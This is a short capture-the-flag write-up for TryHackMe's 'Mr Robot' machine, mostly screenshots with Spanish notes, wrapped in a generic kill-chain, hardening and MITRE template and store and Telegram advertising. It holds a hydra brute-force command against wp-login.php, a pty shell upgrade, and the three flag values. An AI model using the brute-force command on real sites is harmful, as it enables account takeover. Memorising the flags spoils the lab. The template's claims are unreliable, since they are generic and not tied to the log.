# ⚡ SecLabs Playbook: Mr Robot

![SecLabs](https://img.shields.io/badge/SecLabs-Offensive%20Playbook-0ea5e9?style=flat-square) ![Platform](https://img.shields.io/badge/Lab-TryHackMe-22c55e?style=flat-square) ![OS](https://img.shields.io/badge/OS-Linux-f97316?style=flat-square) ![Difficulty](https://img.shields.io/badge/Tier-Medium-8b5cf6?style=flat-square)

> **SecLabs Guides Field Runbook** — Step-by-step offensive playbook for **Mr Robot** (TryHackMe). Full interactive certification tracks and enterprise runbooks are available on **[seclabs-guides.pages.dev](https://seclabs-guides.pages.dev)**.

---

## 0x01 · Lab Blueprint

| Field | Value |
| :--- | :--- |
| **Machine** | `Mr Robot` |
| **Platform** | TryHackMe |
| **OS** | Linux |
| **Tier** | Medium |
| **CVE(s)** | N/A |
| **Initial Entry** | Web Application Exploitation / Default Credentials |
| **Escalation Path** | Abuse of SUID Binaries / Sudo Misconfiguration |
| **Maintainer** | SecLabs Offensive Engineering |

---

## 0x02 · Kill-Chain Breakdown

| Stage | Phase | Focus |
| :---: | :--- | :--- |
| **01** | **Discovery** | Port scanning, daemon fingerprinting, and virtual-host/service mapping |
| **02** | **Enumeration** | Endpoint inspection, banner analysis, and credential/CVE discovery |
| **03** | **Foothold** | Web Application Exploitation / Default Credentials |
| **04** | **Privilege Escalation** | Abuse of SUID Binaries / Sudo Misconfiguration |
| **05** | **Post-Exploitation** | Proof capture, lateral movement checks, and defensive validation |

---

## 0x03 · Execution Log & Evidence

Enumeración:

![step_01.png](./images/step_01.png)

![step_02.png](./images/step_02.png)

![step_03.png](./images/step_03.png)

Primera Flag: 

`073403c8a58a1f80d943455fb30724b9`

```bash
http://10.10.31.155/robots.txt
http://10.10.31.155/key-1-of-3.txt
```

![step_04.png](./images/step_04.png)

![step_05.png](./images/step_05.png)

Segunda flag

822c73956184f694993bede3eb39f959

```bash
http://10.10.31.155/fsocity.dic
hydra -l Elliot -P user.txt 10.10.31.155 http-post-form "/wp-login.php:log=^USER^&pwd=^PWD^:The password you entered for the username Elliot is incorrect." -t 48 
python3 -c 'import pty; pty.spawn("/bin/bash")'

```

![step_06.png](./images/step_06.png)

hydra -l Elliot -P user.txt 10.10.31.155 http-post-form "/wp-login.php:log=^USER^&pwd=^PWD^:The password you entered for the username Elliot is incorrect." -t 48 

![step_07.png](./images/step_07.png)

![step_08.png](./images/step_08.png)

![step_09.png](./images/step_09.png)

tercera flag

04787ddef27c3dee1ee161b21670b4e4

![step_10.png](./images/step_10.png)

![step_11.png](./images/step_11.png)

![step_12.png](./images/step_12.png)

---

## 0x04 · Hardening & Verification Matrix

| Vector | Remediation Control | Verification Command |
| :--- | :--- | :--- |
| **Web Application Exploitation / Default Credentials** | Deploy vendor security patches, disable PHP execution in static folders, and implement reverse proxy rate limits. | `curl -I -s -o /dev/null -w "HTTP Status: %{http_code}" http://$TARGET_IP/uploads/shell.php` |
| **Abuse of SUID Binaries / Sudo Misconfiguration** | Remove unrestricted sudo rules, strip SUID bits (`chmod u-s`), and mandate password re-authentication. | `sudo -l -U target_user 2>&1 | grep -E '(NOPASSWD|ALL)' || echo 'SECURE: No unauthorized sudo privileges'` |

---

## 0x05 · MITRE ATT&CK Reference

| Tactic | Technique ID | Technique Name | Technical Application in Engagement |
| :--- | :--- | :--- | :--- |
| **Reconnaissance** | `T1595.002` | Active Scanning: Vulnerability Scanning | Automated and manual port scanning, banner grabbing, and service discovery |
| **Initial Access** | `T1190` | Exploit Public-Facing Application | Exploitation of exposed network/web service (Web Application Exploitation / Default Credentials) |
| **Execution** | `T1059` | Command and Scripting Interpreter | Interactive reverse shell execution and remote command dispatch |
| **Privilege Escalation** | `T1068 / T1548` | Abuse Elevation Control Mechanism / Exploitation | Local elevation to administrative/root privileges (Abuse of SUID Binaries / Sudo Misconfiguration) |

---

### 🔐 Master Certification Runbooks (SecLabs Guides)

- 🌐 **Interactive Guides Portal:** [https://seclabs-guides.pages.dev](https://seclabs-guides.pages.dev)
- 🛒 **Instant License Store:** [https://seclabs-guides.myshoppex.io](https://seclabs-guides.myshoppex.io)
- 💬 **Telegram Support:** [@seclabs_support](https://t.me/seclabs_support)
